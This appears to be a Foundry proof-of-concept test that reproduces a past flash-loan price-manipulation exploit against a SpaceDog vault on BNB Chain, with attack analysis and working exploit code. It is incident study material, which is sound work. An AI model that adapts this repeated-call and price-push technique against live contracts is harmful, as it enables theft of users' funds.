// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : 52 SPCXB from the vault (~7.1K USDT at the pool price); the attack contract made 6,480.59 USDT
// Attacker : https://bscscan.com/address/0xa56405ed3aa2ff76b93d9ffcffec530d9aea4896
// Attack Contract : https://bscscan.com/address/0x5d68157b791662c2361cc88a2d2b1cfd06f9d122
// Vulnerable Contract : https://bscscan.com/address/0xcc1e0d026fbdd2aead60b7ac0a89253251285ccf
// Attack Tx : https://bscscan.com/tx/0x9b422767311cd725091b7c28ff4acc1c7429737b09824315588be1e40c582061

// @Info
// Vulnerable Contract Code : not verified (SpaceDog vault, BeaconProxy; beacon 0x06bab65c5fe23e1acb53f8d1730130732c3e0b6f, implementation at the attack 0xbaefa2b1aac7bd5c60a46ecc8ebaac28392cfc3d)
// Second attack tx, same block, same method (51 calls, 6,323.99 USDT) : https://bscscan.com/tx/0xb33a6a363ba8be70bc655be9856ea3e9795fb667317c676fdcaeb171db3385fc
// The same day the beacon's implementation was replaced (block 138552985, to 0xaedacea4...) and 103 SPCXB were returned to the vault:
// https://bscscan.com/tx/0x525d2a0008cf72584e8e44ce3bf4f2047cb64bb559b4e380f5fbae05b5ca803c (2026-12-10 17:54:32 UTC)
// SPCXB token : https://bscscan.com/address/0xbe9d156892e55e7154bcd3cb0fea677f9d3103e1

// @Analysis
// Twitter Guy : https://x.com/_sikk718/status/2133111441993679289
//
// The vault holds the SPCXB of the SpaceDog meme token (on Flap) and has a pending order for one SPCXB (minimum out
// 2 wei, request id 5127635 in the order store). Calling the vault with empty calldata, which anyone can do, makes it
// swap 1 SPCXB through the PancakeSwap V3 router along SPCXB -> USDT -> WBNB (0.25% pools). The order is read again, not
// consumed, so the same call can be repeated until the vault's SPCXB runs out (this transaction 52 calls, the next one
// 51), and the minimum out of 2 wei leaves the price unchecked. The attacker flash-borrows 200,000 USDT from Lista
// Moolah and buys WBNB in the USDT/WBNB 0.25% pool first, so every swap of the vault buys WBNB at the pushed price and
// leaves the vault a few wei of WBNB for its 1 SPCXB (the USDT it got for it stays in the pool). The attacker then sells
// the WBNB back into the pool, takes the USDT the vault's swaps left there and repays the loan. The vault's source is
// not published: the entry point is the empty call (fallback). The profit equals the attack transaction's to the wei.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams calldata) external payable returns (uint256);
}

contract SpaceDog_exp is BaseTestWithBalanceLog {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 constant SPCXB = IERC20(0xbe9D156892E55e7154BcD3cB0FEA677F9D3103E1);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    ISwapRouter constant ROUTER = ISwapRouter(0x1b81D678ffb9C0263b24A97847620C99d213eB14);
    address constant VAULT = 0xCC1e0d026fBdd2AEaD60b7aC0A89253251285CCf;

    uint256 constant LOAN = 200_000 ether;
    uint256 constant CALLS = 52;

    function setUp() public {
        fundingToken = address(USDT);
        // The attack is transaction 2 of its block; the two before it leave the result unchanged (checked: same profit as a fork at the transaction).
        vm.createSelectFork("bsc", 138_485_457 - 1);
        vm.label(address(USDT), "USDT");
        vm.label(address(WBNB), "WBNB");
        vm.label(address(SPCXB), "SPCXB");
        vm.label(VAULT, "SpaceDog vault");
        vm.label(address(MOOLAH), "Moolah");
        vm.label(address(ROUTER), "PancakeSwap V3 SwapRouter");
    }

    function testExploit() public balanceLog {
        // The default test contract address already holds some USDT on BSC, so profit is a difference.
        uint256 usdtBefore = USDT.balanceOf(address(this));
        uint256 vaultSpcxb = SPCXB.balanceOf(VAULT);

        USDT.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");

        uint256 profit = USDT.balanceOf(address(this)) - usdtBefore;
        emit log_named_decimal_uint("attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vault SPCXB lost", vaultSpcxb - SPCXB.balanceOf(VAULT), 18);
        assertEq(vaultSpcxb - SPCXB.balanceOf(VAULT), CALLS * 1 ether);
        assertEq(profit, 6_480_593_007_692_511_973_223);
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        USDT.approve(address(ROUTER), type(uint256).max);
        WBNB.approve(address(ROUTER), type(uint256).max);

        // 1. Push the WBNB price up in the USDT/WBNB 0.25% pool.
        swap(address(USDT), address(WBNB), LOAN);

        // 2. Each empty call makes the vault sell 1 SPCXB for USDT and buy WBNB with it, at the pushed price.
        for (uint256 i = 0; i < CALLS; i++) {
            (bool ok,) = VAULT.call("");
            require(ok, "vault call failed");
        }

        // 3. Sell the WBNB back; the pool pays out the USDT the vault's swaps left in it.
        swap(address(WBNB), address(USDT), WBNB.balanceOf(address(this)));
    }

    function swap(address from, address to, uint256 amount) internal {
        ROUTER.exactInputSingle(ISwapRouter.ExactInputSingleParams(from, to, 2500, address(this), block.timestamp, amount, 0, 0));
    }
}
